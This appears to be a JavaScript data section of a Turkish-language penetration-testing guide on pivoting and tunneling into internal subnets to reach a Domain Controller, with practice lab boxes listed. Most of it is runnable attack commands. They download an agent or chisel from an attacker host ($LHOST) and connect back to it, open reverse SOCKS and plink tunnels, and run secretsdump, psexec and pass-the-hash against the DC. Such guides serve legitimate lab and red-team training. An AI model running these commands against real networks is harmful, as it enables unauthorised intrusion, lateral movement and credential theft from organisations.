/* Section 12 — Pivoting & Tunneling (lateral movement into inner subnets) */
window.GW.push({
  id: "pivoting",
  num: 12,
  navTitle: "Pivoting & Tunneling",
  title: "Pivoting & Tunneling",
  stage: "lateral",
  intro:
    "<p>İlk kutuya (foothold) girdin ama asıl hedef — <strong>Domain Controller</strong> — senin doğrudan " +
    "erişemediğin başka bir subnet'te. Foothold makinesi iki ayaklı: bir bacağı senin geldiğin ağda, " +
    "diğer bacağı iç ağda (<code>172.16.x.x</code> / <code>10.10.x.x</code> gibi). Görev: foothold'u bir " +
    "<b>köprü</b>ye çevirip Kali'nden iç ağdaki DC'ye <code>nxc</code>, <code>evil-winrm</code>, " +
    "<code>secretsdump</code> çalıştırmak.</p>" +
    "<p>Önce ana refleks: <b>hangi iç subnet var?</b> Foothold üzerinde <code>ipconfig /all</code> " +
    "(Windows) veya <code>ip a</code> + <code>arp -a</code> ile ikinci NIC'i ve komşuları bul. Sonra " +
    "aşağıdaki yöntemlerden birini seç. <strong>Ligolo-ng</strong> en temizidir (route ekle, tüm subnet " +
    "açılır); SSH varsa <strong>sshuttle</strong> en pratik; ikisi de yoksa <strong>chisel</strong> + " +
    "proxychains her yerde çalışır.</p>",
  callouts: [
    { kind: "tip", text: "**Yöntem seçimi:** Foothold Linux + SSH erişimin var → `sshuttle` (sıfır kurulum). Windows foothold veya SSH yok → `ligolo-ng` (tek binary, route-tabanlı, proxychains gerekmez). Sadece tek port lazımsa → SSH `-L`/`-R`. Kural: **önce ligolo dene**, en az sürtünme onda." },
    { kind: "warn", text: "**proxychains yavaş + TCP-only:** SOCKS üzerinden `nmap` ancak `-sT -Pn -n` (TCP connect) ile çalışır — SYN/UDP/ping geçmez. Ligolo route kullanıyorsan proxychains'e hiç ihtiyacın yok, `nmap`'i normal çalıştırırsın. `nxc`/`impacket` proxychains altında sorunsuz ama yavaştır; sabırlı ol." }
  ],
  tables: [
    {
      title: "Pivot Yöntemi Seçim Matrisi — “elimde ne var → hangi tünel”",
      headers: ["Durum / Elimdeki", "Önerilen yöntem", "İç DC'ye erişim şekli", "Not"],
      rows: [
        ["Foothold Linux + **SSH creds**", "**sshuttle**", "Route otomatik → `nxc smb <dc>` düz çalışır", "Sıfır binary upload, en pratik"],
        ["Windows foothold / SSH yok", "**ligolo-ng**", "`ip route add <subnet>` → tüm araçlar düz çalışır", "En temiz, proxychains gerekmez"],
        ["Herhangi OS, sadece SOCKS istiyorum", "**chisel** R:socks", "`proxychains nxc smb <dc>`", "Her yerde çalışır, TCP-only"],
        ["Tek servise (WinRM/RDP) erişim", "**SSH `-L`** local forward", "`evil-winrm -i 127.0.0.1 -...`", "En dar yüzey, tek port"],
        ["Kali'de dinleyeni foothold'a açmak", "**SSH `-R`** remote forward / **plink -R**", "Reverse shell / relay geri çağrısı", "Windows'ta `plink.exe -R`"],
        ["Dinamik çok-port, tek SSH", "**SSH `-D`** dynamic SOCKS", "`proxychains <araç> <dc>`", "SOCKS4/5, proxychains ile"]
      ]
    }
  ],
  techniques: [
    {
      id: "ligolo-ng",
      title: "Ligolo-ng — Route Tabanlı Tünel (ÖNERİLEN)",
      term: "ligolo-ng reverse TUN pivot",
      when: "Foothold'da ikinci bir NIC gördün (`ipconfig`/`ip a` iç subnet gösteriyor) ve o subnet'teki DC'ye Kali'nden TÜM araçlarla (nmap, nxc, impacket, evil-winrm) doğrudan erişmek istiyorsun. proxychains derdi olmadan.",
      prereq: "Foothold makinesinde kod çalıştırma (shell). Agent binary'sini hedefe yükleyebilme (SMB/HTTP/certutil). Kali'de root (TUN interface açmak için).",
      commands: [
        { label: "Kali (proxy)", code: "# 1) Kali tarafında TUN interface oluştur (bir kez)\nsudo ip tuntap add user $USER mode tun ligolo\nsudo ip link set ligolo up\n\n# 2) proxy/relay'i başlat (self-signed sertifika ile dinle)\n./proxy -selfcert\n# dinler:  0.0.0.0:11601 (agent bağlantısı) + interaktif konsol açılır" },
        { label: "Foothold (agent)", code: "# 3) agent binary'sini hedefe taşı (Kali'de: python3 -m http.server 80)\n#    Linux hedef:\nwget http://$LHOST/agent -O /tmp/agent && chmod +x /tmp/agent\n#    Windows hedef (PowerShell):\n#    iwr http://$LHOST/agent.exe -OutFile C:\\Windows\\Temp\\agent.exe\n\n# 4) agent'i Kali'deki proxy'e geri bağla\n./agent -connect $LHOST:11601 -ignore-cert           # Linux\n# agent.exe -connect $LHOST:11601 -ignore-cert        # Windows" },
        { label: "Ligolo konsol", code: "# 5) proxy konsolunda: gelen session'i seç\nsession\n# [Agent : user@FOOTHOLD] seçildi\n\n# 6) hedefin iç interface/subnet'ini gör\nifconfig\n# ör:  eth1  inet 172.16.5.10/24   ->  route eklenecek subnet: 172.16.5.0/24" },
        { label: "Kali (route)", code: "# 7) YENİ terminal (Kali) — iç subnet'i ligolo TUN'a yönlendir\nsudo ip route add 172.16.5.0/24 dev ligolo\n\n# 8) proxy konsolunda tüneli başlat\nstart\n# artık 172.16.5.0/24 tamamen erişilebilir — proxychains YOK" },
        { label: "İç DC erişimi", code: "# 9) Kali'den DC'ye TÜM araçlar DOĞRUDAN çalışır (127 değil, gerçek iç IP)\nnmap -sT -Pn -p 88,135,389,445,5985 172.16.5.20\nnxc smb 172.16.5.20 -u '$USER' -p '$PASS'\nevil-winrm -i 172.16.5.20 -u '$USER' -p '$PASS'\nimpacket-secretsdump '$DOMAIN/$USER:$PASS@172.16.5.20'" }
      ],
      output: "`start` sonrası ligolo konsolunda `Starting tunnel to <session>` mesajı; Kali'den `ping`/`nmap` iç IP'lere gider (route sayesinde). `nxc smb <dc>` düz çalışır, proxychains'e gerek kalmaz.",
      next: "İç DC'ye SMB/LDAP erişimin var → [[enum]] (BloodHound, ldapsearch) ve [[dumping]] (secretsdump). DC'den domain'e yayıl → [[domainpriv]].",
      stuck: "Agent bağlanmıyor: `-ignore-cert` unuttun ya da 11601 firewall'da kapalı — Kali'de `sudo ufw allow 11601` / bağlantıyı 443 gibi izinli porta al (`./proxy -selfcert -laddr 0.0.0.0:443`). Route ekledin ama erişim yok: `start` yazmadın, veya yanlış subnet (agent `ifconfig` çıktısına bak). Kali'ye geri bağlanan servis (reverse shell) lazımsa ligolo `listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444` ile port-forward kur.",
      boxes: ["Trusted", "Hybrid", "Reflection", "Lustrous", "Sendai"],
      deeper: "Ligolo-ng GitHub (Nicocha30) · HackTricks → Tunneling and Port Forwarding"
    },
    {
      id: "chisel-socks",
      title: "Chisel — Reverse SOCKS Proxy + proxychains",
      term: "chisel reverse SOCKS5",
      when: "Ligolo yükleyemedin veya TUN açamıyorsun (root yok); yine de iç subnet'e çok-portlu erişim istiyorsun. Foothold Kali'ye geri bağlanabiliyor (reverse) — firewall genelde giden trafiğe izin verir.",
      prereq: "Foothold'da kod çalıştırma + chisel binary upload. Kali'de dinleyecek bir port (ör. 8000). Kali'de `proxychains4` kurulu.",
      commands: [
        { label: "Kali (server)", code: "# 1) Kali'de chisel server — reverse mod aç\n./chisel server -p 8000 --reverse\n# dinler: 0.0.0.0:8000, agent'lardan reverse tünel bekler" },
        { label: "Foothold (client)", code: "# 2) chisel'i hedefe taşı, sonra Kali'ye reverse SOCKS aç\n#    Linux:\n./chisel client $LHOST:8000 R:socks\n#    Windows:\n#    chisel.exe client $LHOST:8000 R:socks\n\n# R:socks  =>  Kali'de 127.0.0.1:1080 üzerinde SOCKS5 proxy açar" },
        { label: "proxychains", code: "# 3) Kali'de /etc/proxychains4.conf sonuna ekle (sadece bu satır aktif olsun):\n#   [ProxyList]\n#   socks5 127.0.0.1 1080\nsudo sed -i 's/^socks4.*127.0.0.1 9050/socks5 127.0.0.1 1080/' /etc/proxychains4.conf" },
        { label: "İç DC erişimi", code: "# 4) proxychains ile iç DC'ye vur (TCP-only, -sT -Pn şart)\nproxychains nmap -sT -Pn -n -p 445,5985 172.16.5.20\nproxychains nxc smb 172.16.5.20 -u '$USER' -p '$PASS'\nproxychains evil-winrm -i 172.16.5.20 -u '$USER' -p '$PASS'\nproxychains impacket-secretsdump '$DOMAIN/$USER:$PASS@172.16.5.20'" }
      ],
      output: "Server tarafında `session opened` + `Listening on 127.0.0.1:1080`. `proxychains nxc smb <dc>` zincir üstünden (`|S-chain|-<>-127.0.0.1:1080-<>-...`) DC'ye ulaşır.",
      next: "SOCKS üzerinden [[enum]] ve [[dumping]] çalıştır. Foothold'da SSH varsa daha hızlısı için [[pivoting]] içindeki sshuttle'a geç.",
      stuck: "proxychains `1080 refused`: client bağlanamamış — Kali'de server'ın `--reverse` bayrağı var mı, port 8000 dışa açık mı? `Timeout` çok sık: conf'ta `proxy_dns` yorumla ve `-n` ile DNS'i kapat, `tcp_read_time_out 15000` yap. UDP/SYN taraman boş dönüyor: SOCKS TCP-only'dir, `nmap -sT` kullan. Windows client sürüm uyumsuzluğu: server ile client aynı chisel sürümü olsun.",
      boxes: ["Kaiju", "Push", "Intercept", "Breach", "Hybrid"],
      deeper: "chisel GitHub (jpillora) · 0xdf pivoting yazıları"
    },
    {
      id: "sshuttle",
      title: "sshuttle — SSH Üzerinden Şeffaf VPN-benzeri Route",
      term: "sshuttle transparent proxy",
      when: "Foothold Linux ve elinde geçerli SSH kimliği (parola/anahtar) var. Tek komutla iç subnet'i route'layıp proxychains'siz, düz araçlarla DC'ye erişmek istiyorsun. En az sürtünmeli Linux pivot.",
      prereq: "Foothold'da SSH erişimi (`ssh $USER@$IP` çalışıyor). Hedefte python3 (sshuttle uzakta python kullanır — çoğu Linux'ta var). Kali'de root.",
      commands: [
        { label: "sshuttle", code: "# 1) tek komut: iç subnet'i SSH üzerinden route'la\nsshuttle -r $USER@$IP 172.16.5.0/24\n# parola sorar; arkada iptables kurar, trafiği şeffaf yönlendirir" },
        { label: "sshuttle", code: "# 2) SSH anahtarıyla + DNS'i de tünelle + otomatik subnet keşfi\nsshuttle -r $USER@$IP --ssh-cmd 'ssh -i id_rsa' 172.16.5.0/24 --dns\n\n# alternatif: hedefin route tablosundan subnetleri otomatik al\nsshuttle -r $USER@$IP -N        # -N = uzaktan subnetleri keşfet" },
        { label: "İç DC erişimi", code: "# 3) YENİ terminal — araçlar DOĞRUDAN çalışır (proxychains YOK)\nnxc smb 172.16.5.20 -u '$USER' -p '$PASS'\nevil-winrm -i 172.16.5.20 -u '$USER' -p '$PASS'\nimpacket-secretsdump '$DOMAIN/$USER:$PASS@172.16.5.20'\n# not: sshuttle SYN taramaya izin verir ama yine -Pn öneririm\nnmap -sT -Pn -p 445,5985 172.16.5.20" }
      ],
      output: "sshuttle `Connected to server` + `c : Connected to server.` satırı; başka terminalden iç IP'lere trafik SSH tünelinden geçer. `nxc smb <dc>` düz çalışır.",
      next: "İç ağ route'landı → [[enum]] + [[dumping]]. DC'de kimlik topladıysan [[domainpriv]] (DCSync, golden ticket).",
      stuck: "`command not found: python3` (uzakta): hedefte python yok → sshuttle çalışmaz, [[pivoting]] ligolo/chisel'e geç. `Broken pipe`/kopma: SSH keepalive ekle `--ssh-cmd 'ssh -o ServerAliveInterval=30'`. Root gerektiğini unutma (Kali'de iptables). Yanlış subnet route'ladıysan DC yanıt vermez — foothold'da `ip route` ile doğru CIDR'ı teyit et.",
      boxes: ["Reflection", "Lustrous", "Sendai", "Breach"],
      deeper: "sshuttle docs · HackTricks → Tunneling (sshuttle)"
    },
    {
      id: "ssh-forward",
      title: "SSH Port Forwarding — Local (-L), Remote (-R), Dynamic (-D)",
      term: "ssh -L / -R / -D + plink",
      when: "Elinde SSH var ve ya tek bir iç servise (WinRM/RDP/MSSQL) erişmek (-L), ya Kali'deki dinleyeni foothold'a açmak (-R), ya da tek SSH ile dinamik SOCKS kurmak (-D) istiyorsun. Windows foothold'da SSH yoksa `plink.exe` ile aynısı.",
      prereq: "SSH erişimi (Linux) veya `plink.exe`/`ssh.exe` (Windows foothold). Local forward için hedef iç IP:port bilinmeli.",
      commands: [
        { label: "Local (-L)", code: "# -L : Kali'deki 127.0.0.1:PORT -> foothold üzerinden -> iç hedef:port\n# örn iç DC WinRM'i (172.16.5.20:5985) Kali'de 5985'e getir\nssh -L 5985:172.16.5.20:5985 $USER@$IP\n# başka terminal: evil-winrm'i localhost'a bağla\nevil-winrm -i 127.0.0.1 -u '$USER' -p '$PASS'\n# iç MSSQL örneği: ssh -L 1433:172.16.5.30:1433 $USER@$IP" },
        { label: "Remote (-R)", code: "# -R : foothold'daki PORT -> Kali'deki dinleyene geri (reverse)\n# örn iç makine Kali'deki 80'e ulaşamıyorsa, foothold:8080 -> Kali:80\nssh -R 8080:127.0.0.1:80 $USER@$IP\n# iç hedef artık http://<foothold-ic-ip>:8080 ile Kali payload'una ulaşır" },
        { label: "Dynamic (-D)", code: "# -D : tek SSH ile dinamik SOCKS proxy (Kali'de 1080)\nssh -D 1080 $USER@$IP\n# sonra proxychains (socks5 127.0.0.1 1080) ile iç ağa dallan\nproxychains nxc smb 172.16.5.20 -u '$USER' -p '$PASS'" },
        { label: "plink (Windows)", code: "# Windows foothold, SSH client yok -> plink.exe ile reverse tünel\n# Kali'de sshd açık olmalı (systemctl start ssh)\ncmd.exe /c echo y | plink.exe -R 1080 -l $USER -pw $PASS $LHOST -N\n# -R 1080 : Kali'de 1080 SOCKS -> foothold üstünden iç ağa\n# modern Win: built-in ssh.exe -D 1080 $USER@$LHOST de olur" }
      ],
      output: "-L: `127.0.0.1:5985` açılır, `evil-winrm -i 127.0.0.1` iç DC shell'i verir. -D: Kali'de 1080 SOCKS. plink: `Access granted` sonrası Kali'de reverse SOCKS.",
      next: "Tek servise girdiysen ([[dumping]]) shell/dump al; dinamik SOCKS kurduysan [[enum]] ile iç ağı tara. Daha geniş kalıcı erişim istiyorsan [[pivoting]] ligolo'ya yükselt.",
      stuck: "`-L` bind edemiyor `Address already in use`: farklı local port seç (ör. 15985). `channel_open failure administratively prohibited`: sshd'de `AllowTcpForwarding no` — sunucuya erişimin varsa `/etc/ssh/sshd_config` düzelt, yoksa ligolo'ya geç. plink ilk bağlantıda host-key sorar → `echo y |` ile onayla. Windows `plink` yoksa `certutil -urlcache -f http://$LHOST/plink.exe plink.exe` ile indir.",
      boxes: ["Intercept", "Push", "Kaiju", "Trusted", "Reflection"],
      deeper: "HackTricks → SSH Port Forwarding · PayloadsAllTheThings → Network Pivoting"
    },
    {
      id: "proxychains-cfg",
      title: "proxychains Yapılandırma + İç Ağa Araç Zincirleme",
      term: "proxychains4.conf tuning",
      when: "chisel/SSH `-D`/`-R` ile bir SOCKS proxy (127.0.0.1:1080) kurdun; şimdi impacket, nxc, evil-winrm, smbclient gibi araçları bu SOCKS üstünden iç DC'ye yönlendirmek istiyorsun.",
      prereq: "Çalışan bir SOCKS proxy (ligolo listener değil; chisel/SSH -D/-R çıktısı). `proxychains4` (Kali'de kurulu gelir).",
      commands: [
        { label: "config", code: "# /etc/proxychains4.conf — kritik satırlar\n# 1) strict yerine dynamic_chain (proxy düşerse atla) — opsiyonel\n# 2) DNS sızıntısını yönet, timeout'u artır\n#   proxy_dns\n#   tcp_read_time_out 15000\n#   tcp_connect_time_out 8000\n# 3) [ProxyList] altına SADECE bunu bırak:\n#   socks5 127.0.0.1 1080\ngrep -nE '^(socks|dynamic_chain|strict_chain|proxy_dns|tcp_)' /etc/proxychains4.conf" },
        { label: "config-edit", code: "# default socks4 9050 satırını socks5 1080 yap\nsudo sed -i 's/^socks4[[:space:]].*/socks5 127.0.0.1 1080/' /etc/proxychains4.conf\n# teyit\ntail -n 5 /etc/proxychains4.conf" },
        { label: "İç DC — enum", code: "# SMB / LDAP enum SOCKS üzerinden\nproxychains -q nxc smb 172.16.5.20 -u '$USER' -p '$PASS' --shares\nproxychains -q nxc ldap 172.16.5.20 -u '$USER' -p '$PASS' --bloodhound -c all --dns-server $DC_IP\nproxychains -q smbclient -L //172.16.5.20/ -U '$DOMAIN/$USER%$PASS'" },
        { label: "İç DC — exec/dump", code: "# shell + credential dump SOCKS üzerinden\nproxychains -q impacket-psexec '$DOMAIN/$USER:$PASS@172.16.5.20'\nproxychains -q impacket-secretsdump '$DOMAIN/$USER:$PASS@172.16.5.20'\nproxychains -q evil-winrm -i 172.16.5.20 -u '$USER' -p '$PASS'\n# Pass-the-Hash de zincirden geçer:\nproxychains -q nxc smb 172.16.5.20 -u '$USER' -H '$HASH'" },
        { label: "nmap-socks", code: "# proxychains ile tarama: TCP connect + no-ping + no-dns ZORUNLU\nproxychains -q nmap -sT -Pn -n -p 88,135,139,389,445,464,636,3268,5985,9389 172.16.5.20" }
      ],
      output: "`|S-chain|-<>-127.0.0.1:1080-<>-172.16.5.20:445-<>-OK` satırları; nxc `[+] domain\\user` yeşili, secretsdump NTDS hash'leri döker.",
      next: "İç ağdan hash/creds topladın → [[dumping]] (secretsdump/NTDS) ve [[domainpriv]] (DCSync, golden ticket). BloodHound verisi geldiyse [[acl]] yolları çıkar.",
      stuck: "`proxychains` DNS'te takılıyor: komuta `-n` ekle ve iç IP kullan (isim değil), conf'ta `proxy_dns`'i yorumla. Kerberos (`-k`) SOCKS üstünde saat/isim sorunu yaşar: `/etc/hosts`'a iç DC FQDN'ini yaz ve saati senkronla ([[kerberos]] clock skew). Çok yavaş/kopuyor: `tcp_read_time_out` büyüt, `strict_chain` yerine `dynamic_chain`. Ligolo route kullanıyorsan proxychains'e gerek yok — düz çalıştır.",
      boxes: ["Kaiju", "Push", "Intercept", "Breach", "Sendai"],
      deeper: "proxychains-ng GitHub · HackTricks → Tunneling and Port Forwarding"
    }
  ],
  tablesAfter: [
    {
      title: "Zincir Kutuları — pivot pratiği için hedefler",
      headers: ["Kutu", "Platform", "Pivot dersi"],
      rows: [
        ["**Trusted**", "VulnLab (chain)", "Çok-host domain zinciri; foothold → iç DC ligolo/SSH forward"],
        ["**Hybrid**", "VulnLab (chain)", "Segmentli ağ; SOCKS + proxychains ile iç servislere ulaş"],
        ["**Reflection**", "VulnLab (chain)", "Çok-makineli AD; SSH forward + sshuttle route zinciri"],
        ["**Lustrous**", "VulnLab (chain)", "Delegation + pivot; iç DC'ye ligolo route sonrası [[delegation]]"],
        ["**Kaiju**", "VulnLab (chain)", "Derin segmentasyon; chisel double-pivot + proxychains"],
        ["**Push**", "VulnLab (chain)", "Reverse SOCKS + iç ağ enum; `-R` remote forward pratiği"],
        ["**Intercept**", "VulnLab (chain)", "Relay + pivot; SSH `-L`/`-R` ve ntlmrelayx tüneli"],
        ["**Sendai**", "VulnLab (chain)", "ADCS + pivot; iç DC'ye route sonrası [[adcs]] ESC istismarı"],
        ["**Breach**", "VulnLab (chain)", "Assumed-breach zinciri; sshuttle/proxychains ile full-chain"]
      ]
    }
  ]
});
